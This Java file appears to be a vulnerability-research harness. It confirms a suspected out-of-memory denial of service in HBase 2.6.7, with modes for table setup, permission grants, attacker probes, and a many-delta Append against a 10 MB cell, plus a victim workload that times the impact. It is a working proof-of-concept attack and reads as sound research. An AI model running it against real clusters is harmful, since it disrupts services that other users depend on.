// OOM-exp hbase:B1 stage 3-b confirm harness (2026-12-09): stock HBase 2.6.7 client, AccessController on, `simple` auth.
// The user is HADOOP_USER_NAME (unset = the process user, which the servers treat as the superuser).
// Modes:
//   nsgrant <user> <actions>         (superuser) grant <actions> (letters of RWXCA) on namespace default
//   setup                            (owner) create table t (f); Put r:f:q = 10,485,700 B and c:f:q = 1,024 B; Get both
//   grant <user> <actions>           (owner) grant <actions> on table t (merged with existing)
//   revoke <user> <actions>          (owner) revoke <actions> on table t
//   perms                            (owner) list the permissions on t
//   probe <tag>                      (attacker) Get r, Get c, Append c k=1, Put p: print ALLOWED / DENIED <class>
//   append <row> <k>                 (attacker) one Append on t:<row>, k deltas on f:q, delta i = {(byte) i}
//   victim <stopfile>                (victim) create table victim if missing, then Put + Get of a 1 KiB row every 200 ms
import java.io.File;
import java.util.List;
import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.hbase.Cell;
import org.apache.hadoop.hbase.CellUtil;
import org.apache.hadoop.hbase.HBaseConfiguration;
import org.apache.hadoop.hbase.HConstants;
import org.apache.hadoop.hbase.TableName;
import org.apache.hadoop.hbase.client.Admin;
import org.apache.hadoop.hbase.client.Append;
import org.apache.hadoop.hbase.client.ColumnFamilyDescriptorBuilder;
import org.apache.hadoop.hbase.client.Connection;
import org.apache.hadoop.hbase.client.ConnectionFactory;
import org.apache.hadoop.hbase.client.Get;
import org.apache.hadoop.hbase.client.Put;
import org.apache.hadoop.hbase.client.Result;
import org.apache.hadoop.hbase.client.Table;
import org.apache.hadoop.hbase.client.TableDescriptorBuilder;
import org.apache.hadoop.hbase.security.User;
import org.apache.hadoop.hbase.security.access.AccessControlClient;
import org.apache.hadoop.hbase.security.access.Permission;
import org.apache.hadoop.hbase.security.access.UserPermission;
import org.apache.hadoop.hbase.shaded.protobuf.ProtobufUtil;
import org.apache.hadoop.hbase.shaded.protobuf.generated.ClientProtos.MutationProto.MutationType;
import org.apache.hadoop.hbase.util.Bytes;

public class B1Confirm {
  static final byte[] F = Bytes.toBytes("f");
  static final byte[] Q = Bytes.toBytes("q");
  static final TableName T = TableName.valueOf("t");
  static final TableName VICTIM = TableName.valueOf("victim");

  static void log(String s) {
    System.out.println(System.currentTimeMillis() + " " + s);
    System.out.flush();
  }

  static byte[] fill(int len) {
    byte[] b = new byte[len];
    java.util.Arrays.fill(b, (byte) 0x41);
    return b;
  }

  static Permission.Action[] actions(String letters) {
    Permission.Action[] a = new Permission.Action[letters.length()];
    for (int i = 0; i < letters.length(); i++) {
      switch (letters.charAt(i)) {
        case 'R': a[i] = Permission.Action.READ; break;
        case 'W': a[i] = Permission.Action.WRITE; break;
        case 'X': a[i] = Permission.Action.EXEC; break;
        case 'C': a[i] = Permission.Action.CREATE; break;
        case 'A': a[i] = Permission.Action.ADMIN; break;
        default: throw new IllegalArgumentException(letters);
      }
    }
    return a;
  }

  public static void main(String[] a) throws Exception {
    String mode = a[0];
    Configuration conf = HBaseConfiguration.create();
    if (mode.equals("append")) {
      // the attacker's own client settings (not server constraints), as in stage 2
      conf.setInt("hbase.client.retries.number", 0);
      conf.setInt("hbase.rpc.timeout", 900000);
      conf.setInt("hbase.client.operation.timeout", 1200000);
    } else if (mode.equals("probe")) {
      conf.setInt("hbase.client.retries.number", 0);
    } else if (mode.equals("victim")) {
      conf.setInt("hbase.rpc.timeout", 2000);
      conf.setInt("hbase.client.operation.timeout", 5000);
    }
    log("USER " + User.getCurrent().getShortName() + " mode=" + mode);
    int rc = 0;
    try (Connection c = ConnectionFactory.createConnection(conf)) {
      switch (mode) {
        case "nsgrant":
          AccessControlClient.grant(c, "default", a[1], actions(a[2]));
          log("NSGRANT default " + a[1] + " " + a[2] + " ok");
          break;
        case "setup": setup(c); break;
        case "grant":
          AccessControlClient.grant(c, T, a[1], null, null, actions(a[2]));
          log("GRANT t " + a[1] + " " + a[2] + " ok");
          break;
        case "revoke":
          AccessControlClient.revoke(c, T, a[1], null, null, actions(a[2]));
          log("REVOKE t " + a[1] + " " + a[2] + " ok");
          break;
        case "perms": perms(c); break;
        case "probe": probe(c, a[1]); break;
        case "append": append(c, Bytes.toBytes(a[1]), Integer.parseInt(a[2])); break;
        case "victim": victim(c, new File(a[1])); break;
        default: throw new IllegalArgumentException(mode);
      }
    } catch (Throwable e) {
      log("FAIL " + mode + " " + e.getClass().getName() + ": " + String.valueOf(e.getMessage()).replace('\n', ' '));
      rc = 1;
    }
    System.exit(rc);
  }

  static void setup(Connection c) throws Exception {
    try (Admin admin = c.getAdmin()) {
      admin.createTable(TableDescriptorBuilder.newBuilder(T)
        .setColumnFamily(ColumnFamilyDescriptorBuilder.of(F)).build());
      log("SETUP created t");
    }
    try (Table t = c.getTable(T)) {
      t.put(new Put(Bytes.toBytes("r")).addColumn(F, Q, fill(10485700)));
      log("PUT row=r len=10485700 ok");
      t.put(new Put(Bytes.toBytes("c")).addColumn(F, Q, fill(1024)));
      log("PUT row=c len=1024 ok");
      for (String row : new String[] { "r", "c" }) {
        byte[] v = t.get(new Get(Bytes.toBytes(row)).addColumn(F, Q)).getValue(F, Q);
        log("GET row=" + row + " len=" + (v == null ? -1 : v.length));
      }
    }
  }

  static void perms(Connection c) throws Throwable {
    List<UserPermission> l = AccessControlClient.getUserPermissions(c, "t");
    for (UserPermission p : l) {
      log("PERM " + p);
    }
    log("PERMS n=" + l.size());
  }

  static void probe(Connection c, String tag) {
    try (Table t = c.getTable(T)) {
      try_(tag, "get r", () -> {
        byte[] v = t.get(new Get(Bytes.toBytes("r")).addColumn(F, Q)).getValue(F, Q);
        return "len=" + (v == null ? -1 : v.length);
      });
      try_(tag, "get c", () -> {
        byte[] v = t.get(new Get(Bytes.toBytes("c")).addColumn(F, Q)).getValue(F, Q);
        return "len=" + (v == null ? -1 : v.length);
      });
      try_(tag, "append c k=1", () -> {
        Result r = t.append(new Append(Bytes.toBytes("c")).addColumn(F, Q, new byte[] { 0x42 }));
        return "cells=" + r.size();
      });
      try_(tag, "put p", () -> {
        t.put(new Put(Bytes.toBytes("p")).addColumn(F, Q, fill(8)));
        return "ok";
      });
    } catch (Throwable e) {
      log("PROBE " + tag + " table-open " + e.getClass().getName());
    }
  }

  interface Op { String run() throws Exception; }

  static void try_(String tag, String what, Op op) {
    long s = System.currentTimeMillis();
    try {
      String r = op.run();
      log("PROBE " + tag + " [" + what + "] ALLOWED " + r + " ms=" + (System.currentTimeMillis() - s));
    } catch (Throwable e) {
      Throwable x = e;
      String msg = String.valueOf(e.getMessage()).replace('\n', ' ');
      log("PROBE " + tag + " [" + what + "] DENIED " + x.getClass().getName() + " ms="
        + (System.currentTimeMillis() - s) + " msg=" + (msg.length() > 400 ? msg.substring(0, 400) : msg));
    }
  }

  static void append(Connection c, byte[] row, int k) throws Exception {
    Append ap = new Append(row);
    for (int i = 0; i < k; i++) {
      ap.addColumn(F, Q, new byte[] { (byte) i });
    }
    int reqSize = ProtobufUtil.toMutation(MutationType.APPEND, ap, HConstants.NO_NONCE)
      .getSerializedSize();
    log("APPEND_SEND table=t row=" + Bytes.toString(row) + " k=" + k + " deltas=" + ap.size()
      + " mutationProtoBytes=" + reqSize);
    long t0 = System.currentTimeMillis();
    try (Table t = c.getTable(T)) {
      Result r = t.append(ap);
      long t1 = System.currentTimeMillis();
      Cell[] cells = r.rawCells();
      int n = cells == null ? 0 : cells.length;
      String last = n == 0 ? "-" : String.valueOf(cells[n - 1].getValueLength());
      String lastByte = n == 0 ? "-"
        : String.valueOf(CellUtil.cloneValue(cells[n - 1])[cells[n - 1].getValueLength() - 1] & 0xff);
      log("APPEND_OK cells=" + n + " lastLen=" + last + " lastByte=" + lastByte + " ms=" + (t1 - t0));
    } catch (Throwable e) {
      long t1 = System.currentTimeMillis();
      log("APPEND_FAIL ms=" + (t1 - t0) + " " + e.getClass().getName() + ": "
        + String.valueOf(e.getMessage()).replace('\n', ' '));
      Throwable cause = e.getCause();
      int d = 0;
      while (cause != null && d++ < 5) {
        log("  cause " + cause.getClass().getName() + ": "
          + String.valueOf(cause.getMessage()).replace('\n', ' '));
        cause = cause.getCause();
      }
    }
  }

  static void victim(Connection c, File stop) throws Exception {
    try (Admin admin = c.getAdmin()) {
      if (!admin.tableExists(VICTIM)) {
        admin.createTable(TableDescriptorBuilder.newBuilder(VICTIM)
          .setColumnFamily(ColumnFamilyDescriptorBuilder.of(F)).build());
      }
      log("VICTIM table ready");
    } catch (Throwable e) {
      log("VICTIM create-fail " + e.getClass().getName() + ": " + String.valueOf(e.getMessage()).replace('\n', ' '));
    }
    byte[] val = fill(1024);
    long i = 0;
    Table t = c.getTable(VICTIM);
    while (!stop.exists()) {
      long start = System.currentTimeMillis();
      byte[] row = Bytes.toBytes("v" + (i % 1000));
      op(t, "put", row, val);
      op(t, "get", row, val);
      i++;
      long sl = 200 - (System.currentTimeMillis() - start);
      if (sl > 0) Thread.sleep(sl);
    }
    t.close();
    log("VICTIM stop");
  }

  static void op(Table t, String op, byte[] row, byte[] val) {
    long s = System.currentTimeMillis();
    try {
      if (op.equals("put")) {
        t.put(new Put(row).addColumn(F, Q, val));
      } else {
        Result r = t.get(new Get(row));
        if (r.getValue(F, Q) == null || r.getValue(F, Q).length != val.length) {
          throw new IllegalStateException("bad value");
        }
      }
      System.out.println(s + " " + op + " ok " + (System.currentTimeMillis() - s));
    } catch (Throwable e) {
      System.out.println(s + " " + op + " fail " + (System.currentTimeMillis() - s) + " "
        + e.getClass().getName());
    }
    System.out.flush();
  }
}
